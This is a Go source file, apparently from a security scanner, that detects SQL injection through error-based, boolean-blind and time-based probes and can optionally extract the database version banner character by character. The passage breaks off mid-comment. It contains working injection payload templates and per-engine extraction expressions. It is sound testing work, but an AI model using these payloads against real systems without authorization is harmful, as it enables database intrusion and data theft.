// Package blindsqli detects SQL injection via three complementary
// black-box techniques, tried in order of speed/certainty (see
// testInjectionPoint): error-based (errorbased.go -- a genuine,
// engine-specific SQL error message, with controls ruling out both a
// pre-existing error page and a generic quote-blocking WAF), boolean-
// blind (this file -- comparing a page's response to three variants of
// the same request: a TRUE condition appended to a parameter's value,
// which should read like the original response, a FALSE condition,
// which should read differently, and the untouched original as the
// reference baseline), and time-based (timebased.go -- a SQL sleep
// condition, confirmed via the same proportional-scaling discipline
// this project's other timing checks use, for a target that suppresses
// both error messages and any observable content difference). Every
// candidate-enumeration strategy -- query-string parameters, form
// fields, and URL path segments that look like a resource identifier
// (pathsegments.go) -- reuses the SAME three techniques through the
// SAME testInjectionPoint, so each technique exists exactly once
// regardless of where the candidate injection point came from.
//
// Detection alone (default-on, read-only from the database's point of
// view -- every payload is a SELECT-shaped boolean condition or a
// syntax probe, never a write) only proves the parameter is injectable.
// Going further and actually EXTRACTING real data (opt-in, see
// scope.EnableBlindSQLiExtractionTest) reuses the boolean-blind
// technique's confirmed oracle to binary-search out the database's own
// version banner one character at a time -- a universal, schema-
// independent piece of real data every supported engine exposes
// (@@version / version() / sqlite_version()), chosen deliberately over
// guessing at the target's own table/column names, which would require
// either a schema this check has no way to know or a much larger,
// riskier enumeration pass. Extraction is NOT attempted for the error-
// based or time-based techniques (error-based has no oracle to extract
// through; time-based would need its own multi-second delay per
// extracted bit) -- this is the same "prove it with something real, not
// just a status code" standard this project holds every other check
// to, applied honestly rather than force-fitting extraction where it
// doesn't cleanly apply.
package blindsqli

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"sort"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/oracle"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityHigh = "high"

	maxParamsPerURL    = 6
	maxFieldsPerForm   = 6
	maxExtractChars    = 20
	maxExtractRequests = 220 // hard cap across length + char binary search, regardless of string length found

	// maxPagesToRecheck bounds testSecondOrderField's own otherPages
	// scan -- mirrors storedxss's own identically-purposed, identically-
	// valued constant (see that package's own doc comment for why 10):
	// each entry here multiplies the full error-based/boolean-blind/
	// time-based battery, an unbounded list would make one second-order-
	// candidate form's cost scale with the ENTIRE site's page count.
	maxPagesToRecheck = 10

	// sqlEmptyBaselinePlaceholder replaces a literal empty observed
	// value before it's ever used as testInjectionPoint's "original" --
	// see nonEmptyBaseline's own doc comment for why. A short, nonsense
	// string: never matches real content, purely structural.
	sqlEmptyBaselinePlaceholder = "bbtoolsqlitest"
)

// nonEmptyBaseline substitutes sqlEmptyBaselinePlaceholder for a
// literal empty observed parameter/field value before it's ever used
// as the injection baseline. Found live (2026-10-14, OWASP Juice
// Shop's own /rest/products/search?q=): when the SAME injectable value
// is interpolated into a query's WHERE clause MORE THAN ONCE (a
// common, generic real-world shape -- "match this field OR that field
// against the same typed search term" -- not unique to this target),
// testing with a literal empty original value means the single
// quote character error-based's most basic probe appends can
// coincidentally pair up into a harmless, valid string literal across
// the field's own multiple occurrences in the final query, producing
// NO detectable error at all and completely masking a real, confirmed-
// exploitable injection (confirmed directly: appending a single quote
// to an EMPTY value produced a clean 200/no-error response against the
// real target, while appending the identical quote to literally any
// non-empty value immediately produced a real database error). A
// short, non-empty placeholder never has this coincidental-pairing
// risk, regardless of how many times the template repeats it.
func nonEmptyBaseline(v string) string {
	if v == "" {
		return sqlEmptyBaselinePlaceholder
	}
	return v
}

// paramNameRe extracts the injection-point parameter name from one of
// this package's own Finding.Title values -- testInjectionPoint's
// titles (boolean-blind/error-based/time-based, see errorbased.go/
// timebased.go) always end in "via query parameter <name>" or "via
// field <name>" when the injection point is a real named parameter
// sqlmap's own -p flag can target. Deliberately does NOT match a URL
// path-segment finding's title ("URL path segment 2 (\"123\")", see
// pathsegments.go) -- there is no named parameter there for sqlmap to
// target at all, so ExtractParamName correctly returns ok=false for
// that case rather than extracting a garbage value from the label.
//
// Shared by every caller that needs to know WHICH parameter to hand to
// sqlmap for a deeper hand-to-hand exploitation attempt -- the manual
// HtoH-E button and the automatic per-finding trigger fired the moment
// a scan confirms an injection both need the exact same extraction, so
// it lives here once rather than being duplicated (or drifting)
// between the API and scan-orchestration packages.
var paramNameRe = regexp.MustCompile(`(?:query parameter|field) (\S+)\s*$`)

// ExtractParamName returns the injection-point parameter name encoded
// in one of this package's own Finding.Title values, or ok=false if
// title doesn't match that convention at all (e.g. it's some other
// module's finding entirely).
func ExtractParamName(title string) (name string, ok bool) {
	m := paramNameRe.FindStringSubmatch(title)
	if m == nil {
		return "", false
	}
	return m[1], true
}

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string

	// TrueStatusCode is the HTTP status code that signals the TRUE half
	// of a confirmed boolean-blind oracle (0 when not applicable/known,
	// e.g. an error-based or time-based finding). Passed through to a
	// follow-up sqlmap run (scan.go's triggerAutoSqlmap) as its own
	// --code hint: sqlmap's default comparison comes from diffing
	// response BODIES, which this project's own oracle deliberately
	// does NOT rely on alone (see the status/length check a few lines
	// below) -- a login endpoint whose response embeds a fresh,
	// per-request token (a JWT's "iat" claim, a CSRF nonce, ...) makes
	// every body subtly different even for the identical request
	// repeated twice, which sqlmap's own generic engine sees as
	// "heavily dynamic content" and falls back to a fuzzy text
	// comparison that can miss the exact oracle this project's own
	// module already proved. Found live (2026-10-08, OWASP Juice
	// Shop): sqlmap's hand-to-hand follow-up run on this package's own
	// confirmed finding #178859 (login endpoint, JWT response body)
	// reported "all tested parameters do not appear to be injectable"
	// -- not a 401/auth-failure (already handled separately in
	// sqlmap.go), a genuine detection miss caused by exactly this. Set
	// whenever the confirmed oracle itself IS a clean status-code
	// split (trueStatus/falseStatus below), regardless of what those
	// two codes actually are -- never hardcoded to any specific value.
	TrueStatusCode int
}

// context is one way the injected value reaches SQL: how to wrap the
// original value + a boolean SQL condition into a single payload
// string. trueCond/falseCond are the fixed detection-phase conditions;
// wrap is reused during extraction with a different condition each
// call.
type sqlContext struct {
	name string
	wrap func(original, condition string) string

	// invertOracle is true for a context whose own wrap shape widens
	// the result set when the condition is TRUE (an OR-based bypass)
	// rather than narrowing it from an already-matching baseline (an
	// AND-based refinement, every context before this field existed) --
	// see buildCommentTerminatedContexts' own doc comment for why this
	// family needs it. "TRUE response looks like baseline" is inverted
	// to "FALSE response looks like baseline" throughout
	// testInjectionPoint's own oracle validation/confirmation/
	// extraction-bit logic when this is set, so every caller past that
	// point (sqlContext.wrap's own caller, the extraction bit-oracle)
	// still only ever sees the ordinary, non-inverted "does the
	// condition evaluate true" semantics.
	invertOracle bool
}

var contexts = append([]sqlContext{
	{name: "numeric (unquoted)", wrap: func(original, condition string) string { return original + " AND (" + condition + ")" }},
	{name: "single-quoted string", wrap: func(original, condition string) string { return original + "' AND (" + condition + ") AND '1'='1" }},
	{name: "double-quoted string", wrap: func(original, condition string) string { return original + "\" AND (" + condition + ") AND \"1\"=\"1" }},
}, buildCommentTerminatedContexts()...)

// commentTerminatedParenCloseDepths is how many enclosing parentheses
// a real-world WHERE clause might wrap its own filterable condition in
// before AND-ing in other conditions -- found live (2026-10-14), OWASP
// Juice Shop's own /rest/products/search: `WHERE ((name LIKE '%X%' OR
// description LIKE '%X%') AND deletedAt IS NULL)`, two levels deep.
// The three AND-based contexts above assume a SIMPLE, single-level
// WHERE clause with no extra enclosing parens -- against a nested
// shape like this, they leave those extra parens unbalanced, producing
// a hard SQL syntax error before the injected condition is ever
// evaluated at all, a genuine false negative (confirmed live: this
// project's own standard payload set tried and failed against this
// exact real target, requiring a manually hand-crafted payload to find
// what turned out to be a real, confirmed UNION-extractable injection).
// Not Juice-Shop-specific: wrapping an OR'd group of LIKE filters in
// an extra paren before AND-ing in other conditions (deletedAt IS
// NULL/is-active/tenant-id, commonly) is a generic, common real-world
// query shape. This family closes out every enclosing paren up to the
// tried depth, ORs in the condition, then terminates the rest of the
// statement with a SQL line comment -- the classic, generic boolean-
// blind idiom (confirmed depth=2 produces a clean TRUE=all-rows/
// FALSE=zero-rows split against a fixture modeled on the exact real
// query above) -- rather than trying to precisely re-balance trailing
// syntax the way the AND-based contexts do. Tried across a small,
// fixed range (0..2): real-world filterable WHERE clauses essentially
// never nest this deeply for one field, and each extra depth is one
// more full detection round per candidate parameter.
var commentTerminatedParenCloseDepths = []int{0, 1, 2}

func buildCommentTerminatedContexts() []sqlContext {
	quoteStyles := []struct {
		name  string
		quote string
	}{
		{"numeric (unquoted)", ""},
		{"single-quoted string", "'"},
		{"double-quoted string", "\""},
	}
	var out []sqlContext
	for _, qs := range quoteStyles {
		for _, depth := range commentTerminatedParenCloseDepths {
			qs, depth := qs, depth
			closeParens := strings.Repeat(")", depth)
			out = append(out, sqlContext{
				name: fmt.Sprintf("%s, comment-terminated, %d enclosing paren(s)", qs.name, depth),
				wrap: func(original, condition string) string {
					return original + qs.quote + closeParens + " OR (" + condition + ") -- "
				},
				invertOracle: true,
			})
		}
	}
	return out
}

// dialect is one supported database engine's version-banner
// expression, used only during the extraction phase to figure out
// which engine's function names actually work against this target.
type dialect struct {
	name       string
	lengthExpr string // must be true when 0 < LENGTH(version-expr) <= n
	charExpr   string // must be true when ASCII(SUBSTRING(version-expr, pos, 1)) > code
}

var dialects = []dialect{
	{"MySQL/MariaDB", "(SELECT LENGTH(@@version))<=%d", "(SELECT ASCII(SUBSTRING(@@version,%d,1)))>%d"},
	{"PostgreSQL", "(SELECT LENGTH(version()))<=%d", "(SELECT ASCII(SUBSTRING(version(),%d,1)))>%d"},
	{"Microsoft SQL Server", "(SELECT LEN(@@version))<=%d", "(SELECT ASCII(SUBSTRING(@@version,%d,1)))>%d"},
	// SQLite has no SUBSTRING()/ASCII() -- its own function names are
	// substr()/unicode(). LENGTH() is a real alias for length() in
	// SQLite too, so this is the only entry that needs different
	// function names between its length and char checks.
	{"SQLite", "(SELECT LENGTH(sqlite_version()))<=%d", "(SELECT unicode(substr(sqlite_version(),%d,1)))>%d"},
	// Added 2026-10-23 (a project self-audit fork review): errorbased.go's
	// own sqlErrorSignatures already detects Oracle (so an Oracle
	// injection confirms fine via error-based/boolean-blind), but
	// extraction here had no entry for it -- Oracle's version banner
	// lives in v$version (no bare @@version/version() equivalent),
	// accessed as a scalar subquery; LENGTH/ASCII/SUBSTR are Oracle's
	// own real function names (SUBSTR, not SUBSTRING).
	{"Oracle", "(SELECT LENGTH((SELECT banner FROM v$version WHERE rownum=1)))<=%d", "(SELECT ASCII(SUBSTR((SELECT banner FROM v$version WHERE rownum=1),%d,1)))>%d"},
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

func fetch(ctx context.Context, client *http.Client, method, targetURL string, body io.Reader, contentType string) (status int, respBody string, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, body)
	if err != nil {
		return 0, "", "", err
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", "", err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return 0, "", "", err
	}
	return resp.StatusCode, string(raw), rawreq.Capture(req), nil
}

func closeEnough(a, b int) bool {
	if b == 0 {
		return a == 0
	}
	diff := a - b
	if diff < 0 {
		diff = -diff
	}
	return float64(diff) <= 0.1*float64(b)
}

// fetcher sends one request with the injection point's value set to
// payload and returns the response, plus the exact raw request sent.
type fetcher func(ctx context.Context, payload string) (status int, body string, rawReq string, err error)

// Test tries every query-string parameter on pageURL and every
// non-hidden, non-button field in body's forms for boolean-blind SQL
// injection, bounded to maxParamsPerURL/maxFieldsPerForm respectively.
// extract opts into the real-data-extraction phase once a parameter is
// confirmed injectable (see scope.EnableBlindSQLiExtractionTest).
//
// client is the caller's own HTTP client -- for an authenticated page
// this MUST be the host's authenticated session client (the same
// formClient every other per-page module in scan.go's vuln loop
// already receives, e.g. cmdinjection.Test/ssrf.Test), not a fresh
// anonymous one. Found live (2026-09-24, dssectrainer.24livehost.com):
// this package used to always build its own brand-new, cookie-less
// client internally, so every request it sent to an authenticated page
// (an edit/detail page gated behind login, its "id" parameter genuinely
// vulnerable to SQL injection) landed on the exact same login-redirect
// page for the baseline AND every TRUE/FALSE/error/timing probe alike
// -- an identical response no matter what was injected, which is
// indistinguishable from "not injectable" to every technique this
// package has. A real SQL injection behind a login wall could never be
// confirmed this way, no matter how many pages had it.
// otherPages is every other page this scan has already crawled on this
// same host (mirrors storedxss.Test's own identically-purposed
// parameter) -- used only by testForm's own second-order retry, see
// that function's doc comment for why.
func Test(ctx context.Context, client *http.Client, pageURL, body string, otherPages []string, extract bool, onAttempt func(string)) []Finding {
	var out []Finding
	out = append(out, testQueryParams(ctx, client, pageURL, extract, onAttempt)...)
	out = append(out, testPathSegments(ctx, client, pageURL, extract, onAttempt)...)
	for _, form := range htmlform.Parse(body) {
		out = append(out, testForm(ctx, client, pageURL, form, otherPages, extract, onAttempt)...)
	}
	return out
}

// TestWithFetcher drives this package's own shared confirmation engine
// (testInjectionPoint: error-based first, then boolean-blind with a
// full independent reproduction round, then time-based with 3-round
// proportional scaling -- the identical discipline Test/TestAPIEndpoint
// already use) against ANY injection point reachable via a caller-
// supplied fetch function, not only a query-string parameter, an HTML
// <form> field, or a documented JSON-body field. Built for
// graphqlscan's own GraphQL argument fuzzing (see that package's doc
// comment), but deliberately not GraphQL-specific at all: fetch is
// handed the raw payload string and must return exactly what a plain
// HTTP round-trip would (status/body/raw-request-for-Repeater/error),
// regardless of what request shape it builds around that payload.
// original is the SAME unmodified value the real request would
// otherwise carry at this injection point (used as the TRUE-condition
// baseline every technique below needs) -- see Test's own "original"
// parameter for the identical role in the query-parameter/form-field
// case.
func TestWithFetcher(ctx context.Context, original, label, findingURL string, extract bool, fetch func(ctx context.Context, payload string) (status int, body string, rawReq string, err error), onAttempt func(string)) (Finding, bool) {
	return testInjectionPoint(ctx, fetcher(fetch), original, label, findingURL, extract, onAttempt)
}

// TestAPIEndpoint tries every query-string parameter AND every JSON
// request-body field apischema documented for ONE OpenAPI/Swagger/
// Postman-discovered API endpoint -- the SAME boolean-blind/error-
// based/time-based techniques Test already applies to query params and
// HTML form fields, just reaching a class of injection point Test can
// never see at all: a real PUT/PATCH (or a POST that carries a raw
// JSON body instead of a form-urlencoded one) endpoint. A native HTML
// <form> element can only ever declare method="GET" or method="POST"
// with a form-urlencoded/multipart body -- there is no HTML markup for
// "submit this as PUT" or "submit this as JSON" at all, so a REST-style
// write endpoint's own body fields (the exact shape apischema.Endpoint.
// BodyFields already captures from a documented schema) had zero SQL
// injection coverage before this existed, no matter how vulnerable.
//
// Found live (2026-09-25): a trainer app's own author reported "every
// page has SQLi, before AND after login" while asking whether bbtool
// tests PUT/PATCH bodies at all -- it didn't. Path-templated segments
// in ep.Path (apischema.ResolveURL's own "{id}" -> "1" substitution)
// are exercised but not themselves fuzzed here; Test's own
// testPathSegments already covers the numeric/UUID-shaped-path-segment
// case for a page actually crawled, and an endpoint known only from a
// schema document has no "real" path-segment value to vary around in
// the first place.
func TestAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, extract bool, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		// A GET-method documented endpoint's query params are already
		// reached by Test via apischema.FuzzableURLs feeding this same
		// URL back into the normal crawl-and-test loop as an ordinary
		// page -- testing it again here would just be redundant work
		// against the identical request shape.
		return nil
	}

	// BaselineParams resolves ep's real captured example values (when
	// this Endpoint came from authcrawl's own passively-captured
	// browser traffic -- see apischema.FromRequest) in preference to
	// the hardcoded "1"/"test" placeholder below, and excludes a
	// credential-shaped field (the logged-in account's own email/
	// password) from ever being chosen as the injection TARGET.
	queryNames, bodyNames, baselineQuery, baselineBody := apischema.BaselineParams(ep)
	if len(queryNames) > maxParamsPerURL {
		queryNames = queryNames[:maxParamsPerURL]
	}
	if len(bodyNames) > maxFieldsPerForm {
		bodyNames = bodyNames[:maxFieldsPerForm]
	}
	if len(queryNames) == 0 && len(bodyNames) == 0 {
		return nil
	}

	// newFetcher builds a fetcher that sends ep.Method with every OTHER
	// query param/body field held at its baseline value (same "don't
	// let an unrelated field's validation reject the whole request
	// before the payload's own injection point is ever reached"
	// discipline testForm's own baseline map already uses) while
	// exactly one -- named by kind+name -- carries the payload under
	// test.
	newFetcher := func(kind, name string) fetcher {
		return func(ctx context.Context, payload string) (int, string, string, error) {
			u, err := url.Parse(fullURL)
			if err != nil {
				return 0, "", "", err
			}
			if len(baselineQuery) > 0 {
				vals := url.Values{}
				for k, v := range baselineQuery {
					vals.Set(k, v)
				}
				if kind == "query" {
					vals.Set(name, payload)
				}
				u.RawQuery = vals.Encode()
			}
			var bodyReader io.Reader
			if len(baselineBody) > 0 {
				fields := make(map[string]string, len(baselineBody))
				for k, v := range baselineBody {
					fields[k] = v
				}
				if kind == "body" {
					fields[name] = payload
				}
				raw, jerr := json.Marshal(fields)
				if jerr != nil {
					return 0, "", "", jerr
				}
				bodyReader = bytes.NewReader(raw)
			}
			return fetch(ctx, client, method, u.String(), bodyReader, "application/json")
		}
	}

	var out []Finding
	for _, name := range queryNames {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testInjectionPoint(ctx, newFetcher("query", name), baselineQuery[name], "query parameter "+name, fullURL, extract, onAttempt); ok {
			out = append(out, finding)
		}
	}
	for _, name := range bodyNames {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testInjectionPoint(ctx, newFetcher("body", name), baselineBody[name], "field "+name, fullURL, extract, onAttempt); ok {
			out = append(out, finding)
		}
	}
	return out
}

func testQueryParams(ctx context.Context, client *http.Client, pageURL string, extract bool, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.RawQuery == "" {
		return nil
	}
	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxParamsPerURL {
		names = names[:maxParamsPerURL]
	}

	var out []Finding
	for _, name := range names {
		if ctx.Err() != nil {
			break
		}
		original := nonEmptyBaseline(vals.Get(name))
		f := func(ctx context.Context, payload string) (int, string, string, error) {
			testVals := url.Values{}
			for k, v := range vals {
				testVals[k] = v
			}
			testVals.Set(name, payload)
			testURL := *u
			testURL.RawQuery = testVals.Encode()
			return fetch(ctx, client, http.MethodGet, testURL.String(), nil, "")
		}
		if finding, ok := testInjectionPoint(ctx, f, original, "query parameter "+name, u.String(), extract, onAttempt); ok {
			out = append(out, finding)
		}
	}
	return out
}

func testForm(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, otherPages []string, extract bool, onAttempt func(string)) []Finding {
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	var testableFields []string
	baseline := map[string]string{}
	realValues := map[string]string{}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" {
			continue
		}
		// A credential field (password, or a pre-filled email/username --
		// see htmlform.Input.IsCredentialField) never becomes the
		// injection target and never gets a synthetic bystander value --
		// a page reached during the authenticated crawl is routinely the
		// logged-in account's own edit-profile form; the boolean-blind/
		// time-based technique below APPENDS payload conditions onto a
		// field's real value and resubmits it several times with
		// different conditions, which would repeatedly overwrite a real
		// password/email/username with garbage, silently changing the
		// scan's own login credentials mid-scan. Whatever it already
		// held (possibly empty) is submitted unchanged.
		if in.IsCredentialField() {
			baseline[in.Name] = in.Value
			realValues[in.Name] = in.Value
			continue
		}
		// baseline uses a type-aware synthesized value for every OTHER
		// field submitted alongside the one being tested, so a required
		// email/number/select field doesn't make the whole submission
		// get rejected by validation before the payload's own injection
		// point is ever reached -- realValues keeps the field's true
		// existing value for the field actually under test (unchanged
		// behavior), since that's the real "original" value boolean-
		// blind/error-based/time-based detection appends conditions to.
		baseline[in.Name] = in.SyntheticValue()
		realValues[in.Name] = in.Value
		if in.Type != "hidden" {
			testableFields = append(testableFields, in.Name)
		}
	}
	// See htmlform.Form.SubmitFieldValue's own doc comment: a form gated
	// behind `isset($_GET['Submit'])`/`isset($_POST['submit'])` (an
	// extremely common real-world PHP pattern -- confirmed live,
	// 2026-09-28, against a real DVWA target) never actually runs its
	// handler at all without this, so every baseline/payload request
	// above would otherwise come back IDENTICAL regardless of the
	// injected condition -- a false "no clean split, can't confirm"
	// result on a genuinely vulnerable form, not a real negative.
	if name, value, ok := form.SubmitFieldValue(); ok {
		baseline[name] = value
		realValues[name] = value
	}
	if len(testableFields) > maxFieldsPerForm {
		testableFields = testableFields[:maxFieldsPerForm]
	}

	var out []Finding
	for _, field := range testableFields {
		if ctx.Err() != nil {
			break
		}
		original := nonEmptyBaseline(realValues[field])
		f := func(ctx context.Context, payload string) (int, string, string, error) {
			attempt := map[string]string{}
			for k, v := range baseline {
				attempt[k] = v
			}
			attempt[field] = payload
			data := url.Values{}
			for k, v := range attempt {
				data.Set(k, v)
			}
			if method == http.MethodGet {
				return fetch(ctx, client, http.MethodGet, actionURL+"?"+data.Encode(), nil, "")
			}
			return fetch(ctx, client, method, actionURL, strings.NewReader(data.Encode()), "application/x-www-form-urlencoded")
		}
		if finding, ok := testInjectionPoint(ctx, f, original, "field "+field, actionURL, extract, onAttempt); ok {
			out = append(out, finding)
		}
	}
	if len(out) > 0 || len(otherPages) == 0 || len(testableFields) == 0 {
		return out
	}

	// Nothing found via this form's OWN immediate response on any field
	// -- see openerRefreshSignalRe's own doc comment for the general,
	// real-world idiom (not just DVWA) worth one extra probe request to
	// check for before giving up: a form whose submission tells a
	// DIFFERENT window/tab to reload is a concrete signal the value it
	// just accepted is used somewhere OTHER than this page's own
	// response -- exactly the shape a genuinely vulnerable value would
	// have if this page never shows it being used at all.
	if !formSignalsOpenerRefresh(ctx, client, actionURL, method, baseline) {
		return out
	}
	for _, field := range testableFields {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testSecondOrderField(ctx, client, actionURL, method, baseline, field, pageURL, otherPages, extract, onAttempt); ok {
			out = append(out, finding)
			break // one confirmed second-order finding is enough for this form
		}
	}
	return out
}

// openerRefreshSignalRe matches JS telling a DIFFERENT window/tab to
// reload or navigate -- window.opener.location.reload()/.href=,
// parent.location.*, top.location.* -- the general, well-known idiom a
// "settings saved in a popup" form uses to refresh the page that opened
// it. Found live (2026-09-30, a real DVWA target): its own SQL
// Injection challenge at High security level has NO form/input on the
// page that actually runs the vulnerable query at all -- the one
// injectable field lives on a SEPARATE popup page
// (session-input.php), whose own response literally does
// `<script>window.opener.location.reload(true);</script>` after
// storing the submitted value into $_SESSION['id'], which the OTHER
// (opener) page then reads into an unescaped SQL query. Not DVWA-
// specific: any real site routing a "change your preference/ID/filter"
// popup through this same window.opener.location.reload() convention
// (a genuinely common, pre-SPA-era pattern for a popup settings form
// refreshing its parent) has this exact same shape.
var openerRefreshSignalRe = regexp.MustCompile(`(?i)\b(opener|parent|top)\s*\.\s*location\s*\.\s*(reload|href|assign|replace)\b`)

// formSignalsOpenerRefresh submits form (every field at its baseline/
// synthetic value -- nothing under test yet, just a probe) and reports
// whether the response matches openerRefreshSignalRe. One extra request
// per form, only ever spent when the normal, same-response testing
// above already found nothing -- see testForm's own call site.
func formSignalsOpenerRefresh(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string) bool {
	data := url.Values{}
	for k, v := range baseline {
		data.Set(k, v)
	}
	var status int
	var body string
	var err error
	if method == http.MethodGet {
		status, body, _, err = fetch(ctx, client, http.MethodGet, actionURL+"?"+data.Encode(), nil, "")
	} else {
		status, body, _, err = fetch(ctx, client, method, actionURL, strings.NewReader(data.Encode()), "application/x-www-form-urlencoded")
	}
	if err != nil || status >= 400 {
		return false
	}
	return openerRefreshSignalRe.MatchString(body)
}

// testSecondOrderField mirrors storedxss.Test's own "submit here, check
// everywhere else" pattern (see that package's submitAndCheckWithManualPoC),
// applied to SQL injection: a value that gets STORED by this form (a
// session field, a database row, ...) but used in a SQL query on a
// DIFFERENT page -- or the SAME page, on a LATER request -- rather than
// reflected in this form's own immediate response. Reuses
// testInjectionPoint (and therefore every one of this package's own
// confirmation techniques -- error-based, boolean-blind, time-based,
// extraction -- unchanged) by building a fetcher that submits the
// payload to actionURL FIRST, then returns whatever checkURL's own
// response looks like afterward, instead of the form's own submit
// response.
//
// original is baseline[field] rather than the field's own true pre-
// existing value (unlike the direct-response path above): a "set a new
// value" form's own field is routinely blank with nothing meaningful to
// preserve (DVWA's own session-input.php "id" field has no value=""
// attribute at all), and the boolean-blind technique's wrap functions
// (`original + "' AND (...)"`) only produce a useful TRUE/FALSE split
// when original itself already looks like it could match a real row --
// baseline[field] is this field's own type/name-aware SyntheticValue()
// (see htmlform's own semanticFieldValue "*_id" pattern, added
// alongside this function for exactly this reason), a far more
// plausible real value than an empty string.
func testSecondOrderField(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string, field, pageURL string, otherPages []string, extract bool, onAttempt func(string)) (Finding, bool) {
	original := baseline[field]
	checkPages := append([]string{pageURL}, otherPages...)
	if len(checkPages) > maxPagesToRecheck {
		checkPages = checkPages[:maxPagesToRecheck]
	}
	for _, checkURL := range checkPages {
		if ctx.Err() != nil {
			return Finding{}, false
		}
		// Captured ONCE per checkURL, before testInjectionPoint's whole
		// battery starts (baseline, TRUE, FALSE, a reproduction round of
		// each, ...) -- catches session rotation ACROSS separate f()
		// calls, not just within one: each individual call below already
		// checks its OWN submit-then-check pair is internally consistent
		// (see the beforeSig/afterSubmitSig checks just below), but a
		// baseline captured under session A compared against a TRUE
		// payload's result captured under session B (rotated in BETWEEN
		// those two otherwise-internally-consistent calls) would still
		// be a meaningless comparison without this: two genuinely
		// different sessions' own independent $_SESSION['id'] states,
		// not a real TRUE/FALSE split of the same one.
		//
		// field itself is excluded from every signature captured below
		// (see sessionSignature's own "exclude" parameter): when the
		// storage mechanism IS a cookie sharing the form field's own
		// name (DVWA's own real Blind SQLi High lab: `setcookie('id',
		// $_POST['id'])` -- found live, 2026-09-30), this fetcher's own
		// submit step is SUPPOSED to change that one cookie's value on
		// every single call (a fresh payload each time) -- that is the
		// whole mechanism, not a session rotation. Excluding it means
		// this stays a signal for what actually matters -- some OTHER
		// cookie (a real session/auth identifier) changing out from
		// under this sequence -- in both the cookie-delivered case here
		// and the server-side-session-delivered case (an ordinary
		// PHPSESSID rotation, where field was never a cookie name at
		// all, so excluding it changes nothing).
		roundStartSig := sessionSignature(client, actionURL, field)
		f := func(ctx context.Context, payload string) (int, string, string, error) {
			// See sessionSignature's own doc comment: the value this
			// technique just stored is only actually readable back from
			// checkURL if BOTH requests below land on the exact same
			// server-side session -- captured before the submit and
			// checked again after each request so a session rotation
			// straddling either boundary is caught and reported as an
			// error (which testInjectionPoint already treats as "this
			// attempt didn't produce usable data," see its own `if err
			// != nil { continue }` handling) rather than silently
			// comparing data that was written under one session against
			// a read from a completely different one.
			beforeSig := sessionSignature(client, actionURL, field)
			if beforeSig != roundStartSig {
				return 0, "", "", fmt.Errorf("session cookie already differs from this round's own starting session (rotated sometime since the previous attempt) -- discarding, since comparing this against an earlier attempt made under a different session would be meaningless")
			}
			attempt := map[string]string{}
			for k, v := range baseline {
				attempt[k] = v
			}
			attempt[field] = payload
			data := url.Values{}
			for k, v := range attempt {
				data.Set(k, v)
			}
			var subErr error
			if method == http.MethodGet {
				_, _, _, subErr = fetch(ctx, client, http.MethodGet, actionURL+"?"+data.Encode(), nil, "")
			} else {
				_, _, _, subErr = fetch(ctx, client, method, actionURL, strings.NewReader(data.Encode()), "application/x-www-form-urlencoded")
			}
			if subErr != nil {
				return 0, "", "", subErr
			}
			afterSubmitSig := sessionSignature(client, actionURL, field)
			if afterSubmitSig != beforeSig {
				return 0, "", "", fmt.Errorf("session cookie changed while submitting to %s (likely an auto-relogin after the session expired mid-scan) -- discarding this attempt rather than trusting a write that may have landed on a different session than expected", actionURL)
			}
			status, body, raw, err := fetch(ctx, client, http.MethodGet, checkURL, nil, "")
			if err != nil {
				return 0, "", "", err
			}
			if sig := sessionSignature(client, checkURL, field); sig != afterSubmitSig {
				return 0, "", "", fmt.Errorf("session cookie changed between submitting to %s and checking %s (likely an auto-relogin) -- the value just submitted may never have reached this session", actionURL, checkURL)
			}
			return status, body, raw, nil
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("second-order: submitting field %s at %s (this form's own response shows no SQL-query effect), then checking %s for a stored effect", field, actionURL, checkURL))
		}
		label := fmt.Sprintf("field %s (second-order, stored via %s, observed at %s)", field, actionURL, checkURL)
		if finding, ok := testInjectionPoint(ctx, f, original, label, checkURL, extract, onAttempt); ok {
			return finding, true
		}
	}
	return Finding{}, false
}

// sessionSignature returns a stable, order-independent fingerprint of
// every cookie client.Jar currently holds for target, EXCEPT any named
// excludeName -- used only to DETECT a session rotation (some OTHER
// cookie's value changing between two calls), never to identify a
// session by name, so this needs no knowledge of any specific
// framework's own session cookie name (PHPSESSID, JSESSIONID,
